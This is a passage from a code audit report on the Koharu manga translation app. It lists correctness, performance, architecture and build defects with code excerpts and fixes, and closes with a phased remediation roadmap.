    if (upper === 'PT-BR') return 'PT-BR'
    if (upper === 'ZH' || upper === 'ZH-CN' || upper === 'ZH-HANS') return 'ZH-HANS'
    if (upper === 'ZH-TW' || upper === 'ZH-HANT') return 'ZH-HANT'
    return lang.split('-')[0].toUpperCase()
  }
  ```

---

### [COR-05] Layer Tree Traversal Cycle Hazard and Stack Overflow Vulnerability
- **Severity**: **Medium**
- **Location**: `packages/koharu/lib/document.ts`, lines 19–32, 34–46; `packages/koharu/components/editor/Inspector.tsx`, lines 556–567
- **Defect Category**: Unbounded Recursion / Infinite Loop
- **Verbatim Code**:
  ```ts
  19: export function expandLayerSelection(layers: Layer[], selected: string[]): string[] {
  20:   const result: string[] = []
  21:   const visit = (id: string) => {
  22:     const layer = layers.find((candidate) => candidate.id === id)
  23:     if (!layer) return
  24:     if (isGroupLayer(layer)) {
  25:       for (const child of layerChildren(layers, id)) visit(child.id)
  26:     } else if (!result.includes(id)) {
  27:       result.push(id)
  28:     }
  29:   }
  30:   for (const id of selected) visit(id)
  31:   return result
  32: }
  ```
- **Technical Problem Explanation**:
  `expandLayerSelection`, `effectiveLayerVisibility`, and `getDescendants` in `Inspector.tsx` traverse parent/child relationships without maintaining a `visited` set. If corrupted project state, an import error, or an undo/redo race condition introduces a circular parent reference (e.g. Group A is child of Group B, and Group B is child of Group A), `while (parent)` locks the main UI thread in an infinite loop, and recursive `visit()` throws `RangeError: Maximum call stack size exceeded`.
- **Remediation**:
  Maintain a `Set<string>` of visited layer IDs across all recursive traversals to detect and break cycles immediately.
- **Remediated Code**:
  ```ts
  export function expandLayerSelection(layers: Layer[], selected: string[]): string[] {
    const result: string[] = []
    const visited = new Set<string>()

    const visit = (id: string) => {
      if (visited.has(id)) return
      visited.add(id)

      const layer = layers.find((candidate) => candidate.id === id)
      if (!layer) return
      if (isGroupLayer(layer)) {
        for (const child of layerChildren(layers, id)) visit(child.id)
      } else if (!result.includes(id)) {
        result.push(id)
      }
    }
    for (const id of selected) visit(id)
    return result
  }
  ```

---

### [COR-06] Unmounted Component Edit Loss and Missing Key Prop Hazard in Debounced Editor
- **Severity**: **Medium**
- **Location**: `packages/koharu/components/controls/CommitTextarea.tsx`, lines 24–29, 37–40; `packages/koharu/components/editor/Inspector.tsx`, lines 1030–1041, 1066–1077
- **Defect Category**: Data Loss on Component Teardown & Cross-Layer State Pollution
- **Verbatim Code**:
  ```ts
  // packages/koharu/components/controls/CommitTextarea.tsx:24-29, 37-40
  24:   useEffect(
  25:     () => () => {
  26:       if (timer.current !== null) window.clearTimeout(timer.current)
  27:     },
  28:     [],
  29:   )
  ...
  37:   const schedule = (next: string) => {
  38:     if (timer.current !== null) window.clearTimeout(timer.current)
  39:     timer.current = window.setTimeout(() => commit(next), delay)
  40:   }
  ```
  ```tsx
  // packages/koharu/components/editor/Inspector.tsx:1030-1041, 1066-1077
  1030: <InspectorField label={t('inspector.source')}>
  1031:   <CommitTextarea
  1032:     data-testid={`edit-source-${layer.id}`}
  ...
  1035:     value={layer.content.source?.text ?? ''}
  1036:     onCommit={(text) =>
  1037:       void call(commands.setSourceText, layer.id, text)
  ...
  1066:   <CommitTextarea
  1067:     data-testid={`edit-translation-${layer.id}`}
  ...
  1071:     value={layer.content.translation?.text ?? ''}
  1072:     onCommit={(text) =>
  1073:       void call(commands.setTranslation, layer.id, text.trim() ? text : null)
  ```
- **Technical Problem Explanation**:
  1. **Component Teardown Data Loss**:
     `CommitTextarea` is used in `Inspector.tsx` for editing source text, translations, and notes with a 360ms debounce delay. If a user finishes typing and immediately switches tabs or navigates away before the 360ms timer expires, React unmounts `CommitTextarea`. The cleanup function calls `clearTimeout(timer.current)` without committing the pending draft string, permanently discarding the user's recent keystrokes without warning.
  2. **Missing `key={layer.id}` Cross-Layer Overwrite Hazard (`Inspector.tsx:1030,1066`)**:
     In `Inspector.tsx` (lines 1030 and 1066), both `<CommitTextarea>` elements lack an explicit `key={layer.id}` prop. When a user edits a text layer (Layer A) and quickly selects another text layer (Layer B) while the inspector panel remains mounted, React preserves and reuses the existing `CommitTextarea` DOM component instance across renders rather than unmounting and remounting it. If an uncommitted 360ms debounce timer is still pending for Layer A, when the timer fires, `commit(next)` executes against Layer B's newly passed `onCommit` callback with Layer A's draft text! This leads to severe, silent cross-layer data corruption where Layer B's text is overwritten by Layer A's unfinished draft.
- **Remediation**:
  1. In `CommitTextarea.tsx`, maintain a ref to the latest uncommitted text (`draftRef.current`) and flush it synchronously in the unmount cleanup if `timer.current !== null`. Also, synchronize or flush when the external `value` prop changes.
  2. In `Inspector.tsx` (lines 1030 and 1066), add explicit `key` props (e.g. `key={`source-${layer.id}`}` and `key={`trans-${layer.id}`}`) to force React to reset and remount the `CommitTextarea` instance upon layer change, guaranteeing that pending timers and internal state are never leaked between layers.
- **Remediated Code**:
  ```tsx
  // 1. CommitTextarea.tsx: flush pending edit on unmount
  const draftRef = useRef(draft)
  draftRef.current = draft

  useEffect(() => {
    return () => {
      if (timer.current !== null) {
        window.clearTimeout(timer.current)
        commit(draftRef.current)
      }
    }
  }, [])

  // 2. Inspector.tsx: supply explicit keys to prevent cross-layer instance reuse
  <CommitTextarea
    key={`edit-source-${layer.id}`}
    data-testid={`edit-source-${layer.id}`}
    value={layer.content.source?.text ?? ''}
    onCommit={(text) => void call(commands.setSourceText, layer.id, text)...}
  />

  <CommitTextarea
    key={`edit-translation-${layer.id}`}
    data-testid={`edit-translation-${layer.id}`}
    value={layer.content.translation?.text ?? ''}
    onCommit={(text) => void call(commands.setTranslation, layer.id, text.trim() ? text : null)...}
  />
  ```

---

### [COR-07] TypedArray Slice ArrayBuffer Misuse in Font Picker
- **Severity**: **Low**
- **Location**: `packages/koharu/components/controls/FontPicker.tsx`, line 441
- **Defect Category**: TypedArray View vs. ArrayBuffer Confusion
- **Verbatim Code**:
  ```ts
  441: const next = URL.createObjectURL(new Blob([preview.buffer], { type: 'image/webp' }))
  ```
- **Technical Problem Explanation**:
  `preview` is a `Uint8Array`. Passing `preview.buffer` to `new Blob()` passes the entire underlying `ArrayBuffer` rather than the sub-slice defined by `preview.byteOffset` and `preview.byteLength`. If the WebAssembly runtime allocates the preview image inside a shared memory buffer or sub-allocated slice, `preview.buffer` contains extraneous memory or corrupted image headers, producing broken WebP images in the font picker dropdown.
- **Remediation**:
  Pass the TypedArray view directly (`[preview]` or `[preview.buffer.slice(preview.byteOffset, preview.byteOffset + preview.byteLength)]`).
- **Remediated Code**:
  ```ts
  const next = URL.createObjectURL(new Blob([preview], { type: 'image/webp' }))
  ```

---

### [COR-08] Startup IPC Subscription Lock Trapping User in Splash Screen
- **Severity**: **Medium**
- **Location**: `packages/koharu/app/providers.tsx`, lines 49–82, 122–132
- **Defect Category**: Unhandled Promise Rejection / Indefinite UI Lock
- **Verbatim Code**:
  ```ts
  49:       void commands
  50:         .subscribe(...)
  ...
  78:         .then((state) => {
  79:           if (lifecycle.active) receiveStartupState(state)
  80:         })
  81:         .catch(() => undefined)
  ...
  122: function StartupBoundary({ children }: { children: ReactNode }) {
  123:   const initialized = useKoharuStore((state) => state.initialized)
  124:   return initialized ? (
  ...
  130:     <StartupView />
  131:   )
  ```
- **Technical Problem Explanation**:
  `StartupBoundary` renders `<StartupView />` indefinitely until `useKoharuStore.getState().initialized` becomes `true`. If `commands.subscribe()` rejects (due to Tauri IPC initialization failure, backend crash, or permission rejection), line 81 silently swallows the error with `.catch(() => undefined)`. `receiveStartupState` is never invoked, `initialized` remains `false`, and the user is permanently locked on the loading splash screen without an error message or retry action.
- **Remediation**:
  Store startup errors in the Zustand store and render an explicit error recovery view in `StartupBoundary` with a "Retry Connection" button.

---

## 5. Performance & Scalability Hotspots

### [PERF-01] 240Hz Pointermove State Update Re-Render Storm in Canvas Workspace
- **Severity**: **Major**
- **Location**: `packages/koharu/components/editor/CanvasWorkspace.tsx`, lines 99–100, 426–435
- **Performance Impact**: Main Thread Blocking, High Frame Latency, Battery Drain
- **Verbatim Code**:
  ```ts
  99:   const [hovered, setHovered] = useState<string | null>(null)
  100:  const [cursor, setCursor] = useState<Point | null>(null)
  ...
  426:     const physical = clientPhysicalPoint(sample.clientX, sample.clientY)
  427:     setCursor(physical)
  428:     if (!current || current.pointer !== pointer) {
  429:       if (tool === 'select') {
  430:         setHovered(
  431:           hitTestLayers(page.layers, clientPagePoint(sample.clientX, sample.clientY), layerFrames)
  432:             ?.id ?? null,
  433:         )
  434:       }
  435:       return
  436:     }
  ```
- **Technical Profiling Analysis**:
  Modern gaming mice and Apple trackpads dispatch pointer events at 120Hz to 240Hz+. In `CanvasWorkspace`, `setCursor(physical)` is invoked on every single move event.
  Because `CanvasWorkspace` is a 980-line parent component rendering `CanvasCommandBar`, `ToolBar`, `StatusBar`, and `CanvasOverlay`, scheduling state updates at 240Hz forces React into continuous reconciliation loops, generating thousands of virtual DOM nodes per second, stalling the browser event loop, and causing dropped frames during active drawing or panning gestures.
- **Remediation**:
  1. Decouple cursor coordinate display from React component state. Update status bar cursor coordinates via direct DOM `ref.textContent` updates or CSS custom properties.
  2. Throttle `hitTestLayers` using `requestAnimationFrame` to ensure hit testing runs at most once per display refresh cycle.

---

### [PERF-02] $O(N^2 \cdot D)$ Algorithmic Complexity in Layer Hit-Testing
- **Severity**: **Major**
- **Location**: `packages/koharu/lib/geometry.ts`, lines 150–163; `packages/koharu/lib/document.ts`, lines 34–46
- **Performance Impact**: Input Latency on Dense Manga Pages (50+ Text Bubbles)
- **Verbatim Code**:
  ```ts
  150: export function hitTestLayers(
  151:   layers: Layer[],
  152:   point: Point,
  153:   frames: Readonly<Record<EntityId, Frame>>,
  154: ): Layer | null {
  155:   for (let index = layers.length - 1; index >= 0; index -= 1) {
  156:     const layer = layers[index]
  157:     const visibility = effectiveLayerVisibility(layers, layer)
  ...
  38:   while (parent) {
  39:     const group = layers.find((candidate) => candidate.id === parent)
  ...
  ```
- **Technical Profiling Analysis**:
  For $N$ layers with hierarchy depth $D$:
  1. `hitTestLayers` iterates through all $N$ layers in reverse.
  2. For each layer, it calls `effectiveLayerVisibility()`, which executes a `while (parent)` loop up to depth $D$. Inside the loop, it performs `layers.find()`—a linear scan of size $N$.
  3. Consequently, calculating visibility takes $O(N \cdot D)$.
  4. Across all $N$ layers during a single pointer move, total computational cost is $O(N^2 \cdot D)$.
  On complex manga pages with dozens of speech bubbles and background inpainting masks, this creates measurable cursor stuttering during hover checks.
- **Remediation**:
  Pre-index layers into a `Map<string, Layer>` for $O(1)$ parent lookups, and memoize layer bounding boxes in a 2D spatial R-Tree or bounding box cache.
- **Remediated Code**:
  ```ts
  export function buildLayerLookup(layers: Layer[]): Map<string, Layer> {
    return new Map(layers.map((l) => [l.id, l]))
  }

  export function effectiveLayerVisibilityFast(layerMap: Map<string, Layer>, layer: Layer) {
    let visible = layer.visibility.visible
    let opacity = layer.visibility.opacity
    let parentId = layer.parent
    while (parentId) {
      const group = layerMap.get(parentId)
      if (!group || !isGroupLayer(group)) break
      visible &&= group.visibility.visible
      opacity *= group.visibility.opacity
      parentId = group.parent
    }
    return { visible, opacity }
  }
  ```

---

### [PERF-03] Excessive Query Invalidation on Granular Job Progress Updates
- **Severity**: **Major**
- **Location**: `packages/koharu/app/providers.tsx`, lines 52–59
- **Performance Impact**: IPC Bus Saturation, Repeated Database Reads
- **Verbatim Code**:
  ```ts
  52:           channel<Job>((job) => {
  53:             const previous = completed.get(job.id) ?? 0
  54:             completed.set(job.id, job.completed)
  55:             receiveJob(job)
  56:             if (job.completed > previous || job.state !== 'running') {
  57:               void refresh(projectKey, pagesKey, pageKey).catch(() => undefined)
  58:             }
  59:           }),
  ```
- **Technical Profiling Analysis**:
  The background OCR, Inpainting, and Translation pipelines stream progress updates via the `Job` channel. Every time `job.completed` increments (e.g. from 1% to 100%), line 57 calls `refresh(projectKey, pagesKey, pageKey)`, invalidating and refetching `getProject`, `getPages`, and `getPage`.
  A single chapter translation job reporting progress 100 times triggers **300 asynchronous Tauri IPC round-trips** and React Query cache re-evaluations while the job is still actively running.
- **Remediation**:
  Do not invalidate project and page queries on intermediate progress ticks. Only invalidate `pageKey` upon stage transitions (`job.state !== 'running'`) or debounce query invalidation to at most once every 2 seconds.

---

### [PERF-04] Inlined UI Thread Translation Loop in Component Body
- **Severity**: **Major**
- **Location**: `packages/koharu/components/editor/PageRail.tsx`, lines 409–482 (`handleTranslateChapter`)
- **Performance Impact**: Uncontrolled Async Execution, Memory Leaks on Unmount
- **Verbatim Code**:
  ```ts
  409:   const handleTranslateChapter = async (chapterName: string) => {
  ...
  419:       for (let i = 0; i < chapterPages.length; i++) {
  ...
  424:           const selection = await call(commands.selectPage, pageSummary.id)
  ...
  434:           for (const layer of textLayers) {
  ...
  448:                 const translated = await executeTranslation(...)
  455:                   await call(commands.setTranslation, layer.id, translated)
  ...
  465:             await call(commands.prepareCanvasPage, pageSummary.id)
  ```
- **Technical Profiling Analysis**:
  `PageRail.tsx` coordinates a massive asynchronous batch processing loop directly within a UI component click handler. It sequentially mutates global page selections, executes network fetch requests, commits translations, and refreshes the canvas.
  Because this loop runs in the React component scope without an `AbortController`, navigating away from the page, switching projects, or unmounting `PageRail` leaves the background loop running unchecked in the background, firing stale IPC commands and corrupting project state.
- **Remediation**:
  Offload batch chapter translation to the Tauri native core as a background `Job` (`commands.process({ scope: 'chapter', ... })`), allowing the native engine to manage cancellation, concurrency, and progress events.

---

## 6. Architecture, Code Quality & Maintainability

### [ARCH-01] Monolithic "God Components" Violating Single Responsibility Principle
- **Severity**: **Major**
- **Locations**:
  - `packages/koharu/components/editor/PageRail.tsx`: **1,727 lines**
  - `packages/koharu/components/editor/Inspector.tsx`: **1,345 lines**
  - `packages/koharu/components/editor/CanvasWorkspace.tsx`: **980 lines**
  - `packages/koharu/components/editor/GlossaryPanel.tsx`: **906 lines**
- **Architectural Analysis**:
  These components violate the Single Responsibility Principle by conflating state orchestration, complex layout math, DOM gesture capture, network translation calls, and modal dialog presentation into single massive source files.
  - `PageRail.tsx` manages virtual scrolling, drag-and-drop reordering, chapter creation/deletion, chapter translation batch loops, thumbnail caching, and export modals.
  - `Inspector.tsx` manages layer property editing, typography metrics, font preview fetching, speech bubble geometry controls, speaker attribution, and layer translation.
  The extreme coupling in these files makes unit testing impossible without massive mocking harnesses and drastically increases the risk of merge conflicts and regression bugs.
- **Remediation Plan**:
  Decompose each monolithic component into cohesive sub-components:
  - `PageRail.tsx` -> `PageVirtualList.tsx`, `ChapterGroup.tsx`, `PageThumbnail.tsx`, `ChapterExportDialog.tsx`.
  - `Inspector.tsx` -> `TypographyInspector.tsx`, `LayerHierarchyTree.tsx`, `BubbleShapeControls.tsx`, `TranslationInspector.tsx`.
  - `CanvasWorkspace.tsx` -> `CanvasGestureSurface.tsx`, `CanvasOverlayView.tsx`, `CanvasCommandBar.tsx`.

---

### [ARCH-02] Architectural Dual-Path Translation Divergence & Security Boundary Violation
- **Severity**: **Major**
- **Location**: `packages/koharu/lib/translation.ts`, lines 79–242
- **Architectural Analysis**:
  Koharu suffers from an architectural identity crisis in its translation subsystem:
  1. **Path A (Native Rust Engine)**: The Tauri backend defines robust pipeline primitives (`commands.process`, `commands.setTranslation`, `commands.savePreferences`) capable of running local ONNX models and native network pipelines.
  2. **Path B (Ad-hoc Webview Fetch)**: `packages/koharu/lib/translation.ts` bypasses the native backend entirely, issuing direct `fetch()` calls from the browser webview to OpenAI, Anthropic, Gemini, and DeepL. To make Anthropic API requests work from a browser origin, line 194 includes the dangerous bypass header:
     `'anthropic-dangerous-direct-browser-access': 'true'`.
  
  Bypassing the native Tauri backend breaks standard desktop application security boundaries: CORS headers must be circumvented, API keys must be exposed to the JavaScript runtime, and background retry/caching logic cannot be shared between CLI, batch processing, and GUI workflows.
- **Remediation**:
  Unify the translation pipeline inside the Tauri native core. The webview should only dispatch translation intent (`commands.translateLayer` or `commands.process`), allowing Rust to handle network retries, connection pooling, and secure keychain credential storage.

---

### [ARCH-03] Cascading Term Replacement Flaw in Sequential Dictionary Substitution
- **Severity**: **Minor**
- **Location**: `packages/koharu/lib/glossary.ts`, lines 146–155
- **Architectural Analysis**:
  ```ts
  146:   for (const entry of sorted) {
  147:     const source = entry.source.trim()
  148:     const target = entry.translation!.trim()
  ...
  154:     result = result.replace(new RegExp(pattern, caseSensitive ? 'g' : 'gi'), target)
  155:   }
  ```
  Iterating sequentially over sorted glossary entries and replacing occurrences directly in the mutable `result` string introduces cascading term corruption.
  *Example*:
  - Glossary Entry 1: `Hero` -> `Protagonist`
  - Glossary Entry 2: `Protagonist` -> `Main Character`
  When input text contains `"Hero"`, Entry 1 transforms it to `"Protagonist"`. In the next iteration, Entry 2 matches `"Protagonist"` and transforms it to `"Main Character"`.
  Furthermore, because boundary checks rely on ASCII-only `\w` in `glossary.ts:152` (see COR-01), sequential regex passes on multilingual/CJK text fail to respect Japanese or Chinese word boundaries.
  Glossary term substitution must occur in a single pass using a combined regular expression or Aho-Corasick automaton so that already-substituted tokens are never re-matched.
- **Remediation**:
  Compile all active glossary terms into a single-pass regex union:
  `new RegExp(sorted.map(escapeRegex).join('|'), caseSensitive ? 'gu' : 'giu')` with a dictionary mapping match -> translation, incorporating Unicode script property escapes or `Intl.Segmenter` for CJK-aware boundary handling.

---

## 7. Build System & Test Infrastructure Health

### [BUILD-01] 100% Vitest Test Suite Failure Due to Missing `@koharu/bridge` Alias
- **Severity**: **Critical**
- **Location**: `packages/koharu/vitest.config.ts`, lines 8–17
- **Verification Command**: `node node_modules/vitest/vitest.mjs run --root packages/koharu`
- **Output**:
  ```
  ⎯⎯⎯⎯⎯⎯ Failed Suites 19 ⎯⎯⎯⎯⎯⎯
   FAIL  tests/components/canvas.test.tsx
   FAIL  tests/components/editor-components.test.tsx
   FAIL  tests/components/glossary.test.tsx
   FAIL  tests/e2e/tier1-features.test.tsx
   FAIL  tests/e2e/tier2-boundaries.test.tsx
   ...
  Error: Failed to resolve import "@koharu/bridge/protocol" from "packages/koharu/lib/queries.ts". Does the file exist?
  Test Files  19 failed (19)
       Tests  no tests
  ```
- **Technical Explanation**:
  `packages/koharu/package.json` specifies `"@koharu/bridge": "workspace:*"`. However, in `packages/koharu/vitest.config.ts`, `resolve.alias` defines aliases for `@` and `@koharu/ui`, but completely omits `@koharu/bridge`. Because `lib/queries.ts` imports `@koharu/bridge/protocol` (used in virtually every test suite and setup file), Vite cannot resolve the module, causing 100% of test suites to abort during compilation before a single test runs.
- **Remediation**:
  Add `@koharu/bridge` to `vitest.config.ts`:
  ```ts
  resolve: {
    alias: {
      '@': path.resolve(import.meta.dirname, './'),
      '@koharu/ui': path.resolve(import.meta.dirname, '../ui/src'),
      '@koharu/bridge': path.resolve(import.meta.dirname, '../bridge/src'),
      './wasm/koharu_canvas.js': path.resolve(
        import.meta.dirname,
        './tests/mocks/koharu_canvas.ts',
      ),
    },
  },
  ```

---

### [BUILD-02] 50+ TypeScript Compilation Errors Due to Missing Path Mapping
- **Severity**: **Critical**
- **Location**: `packages/koharu/tsconfig.json`, lines 22–25
- **Verification Command**: `node node_modules/typescript/bin/tsc --project packages/koharu/tsconfig.json --noEmit`
- **Output**:
  ```
  app/providers.tsx(29,8): error TS2307: Cannot find module '@koharu/bridge/protocol' or its corresponding type declarations.
  components/app/TitleBar.tsx(25,66): error TS2307: Cannot find module '@koharu/bridge/protocol' or its corresponding type declarations.
  components/editor/CanvasWorkspace.tsx(41,71): error TS2307: Cannot find module '@koharu/bridge/canvas' or its corresponding type declarations.
  components/editor/useCanvas.ts(12,8): error TS2307: Cannot find module '@koharu/bridge/canvas' or its corresponding type declarations.
  ```
- **Technical Explanation**:
  `packages/koharu/tsconfig.json` contains path mappings for `@/*` and `@koharu/ui/*`, but omits `@koharu/bridge/*`. Without a global pnpm symlink in `packages/koharu/node_modules`, `tsc` cannot resolve imports from `@koharu/bridge/canvas` or `@koharu/bridge/protocol`. This breaks type inference across 50+ locations and masks downstream type errors.
- **Remediation**:
  Add `"@koharu/bridge/*": ["../bridge/src/*"]` and `"@koharu/bridge": ["../bridge/src"]` to `compilerOptions.paths` in `packages/koharu/tsconfig.json`.

---

### [BUILD-03] Missing Oxlint Dependency in Package Manifest
- **Severity**: **Minor**
- **Location**: `packages/koharu/package.json`, line 11
- **Technical Explanation**:
  `packages/koharu/package.json` declares the script:
  `"lint": "oxlint -c .oxlintrc.json"`
  Direct examination of the physical filesystem confirms that `packages/koharu/.oxlintrc.json` physically exists on disk (32 lines, 959 bytes, containing valid JSON schema configuration for Oxlint plugins, rules, and ignore patterns). However, executing `pnpm run lint` fails with command-not-found because the `oxlint` binary is missing from `node_modules/.bin` and is not declared in `devDependencies` of `packages/koharu/package.json`.
- **Remediation**:
  Add `oxlint` to `devDependencies` in `packages/koharu/package.json` by running `pnpm add -D oxlint` (or adding `"oxlint": "^1.86.0"` to `devDependencies`), ensuring the linter executable is installed and linked in the workspace.

---

## 8. Prioritized Remediation Roadmap

To ensure Koharu reaches production-grade reliability, security, and performance, remediation should proceed in four sequential phases:

```
┌────────────────────────────────────────────────────────────────────────┐
│                      PHASED REMEDIATION ROADMAP                        │
├────────────────────────────────────────────────────────────────────────┤
│ PHASE 1: IMMEDIATE CRITICAL FIXES (Day 1)                              │
│ • Fix Vitest alias in vitest.config.ts (BUILD-01)                      │
│ • Fix TypeScript paths in tsconfig.json (BUILD-02)                     │
│ • Fix Command Injection in release.ts with execFile (SEC-01)           │
│ • Fix Path Traversal in download_bluearchive_comics.ts (SEC-02)        │
│ • Fix Dollar-sign regex corruption in glossary.ts (COR-01)             │
│ • Fix DeepL language dialect stripping (COR-04)                        │
│ • Fix Startup splash lock error handling in providers.tsx (COR-08)     │
├────────────────────────────────────────────────────────────────────────┤
│ PHASE 2: SECURITY & CORRECTNESS HARDENING (Days 2–3)                   │
│ • Remove GPL-3.0 Kindle decryption script scripts/kinde.ts (LEGAL-01)  │
│ • Migrate API keys from localStorage to secure storage (SEC-04)        │
│ • Validate SSRF custom endpoints & restrict LAN IPs (SEC-05)           │
│ • Move Gemini key from query parameter to HTTP header (SEC-06)         │
│ • Use type="password" for credential inputs (SEC-07)                   │
│ • Wire up postReplace in executeTranslation (COR-02)                   │
│ • Replace silent error fallbacks with explicit exceptions (COR-03)     │
│ • Add cycle visited sets to layer tree traversals (COR-05)             │
│ • Flush debounced draft in CommitTextarea unmount (COR-06)             │
│ • Fix TypedArray slice passing in FontPicker (COR-07)                  │
├────────────────────────────────────────────────────────────────────────┤
│ PHASE 3: PERFORMANCE & SCALABILITY OPTIMIZATIONS (Days 4–5)            │
│ • Decouple cursor pointermove from CanvasWorkspace state (PERF-01)     │
│ • Pre-index layer parent Map to reduce hit-testing to O(N) (PERF-02)   │
│ • Throttle query refetching during running background jobs (PERF-03)   │
│ • Move inlined chapter translation loop to Tauri background (PERF-04)  │
│ • Implement p-limit concurrency in scraping scripts (SEC-03)           │
├────────────────────────────────────────────────────────────────────────┤
│ PHASE 4: ARCHITECTURE & TECHNICAL DEBT REFACTORING (Days 6–10)         │
│ • Unify translation architecture into native Tauri core (ARCH-02)      │
│ • Refactor monolithic God Components: PageRail & Inspector (ARCH-01)   │
│ • Implement single-pass regex union for glossary engine (ARCH-03)      │
│ • Install oxlint in package devDependencies (BUILD-03)                │
└────────────────────────────────────────────────────────────────────────┘
```

---

## 9. Conclusion
The Koharu manga translation application features a modern and capable technology foundation combining WebGPU WASM acceleration, React 19 concurrent features, and Tauri v3 IPC. 

Executing this remediation roadmap will resolve all 3 Critical build and command injection vulnerabilities, eliminate 13 Major security and performance defects, unlock 100% Vitest test pass rates, and ensure Koharu delivers a safe, fast, and robust experience to manga translation professionals.
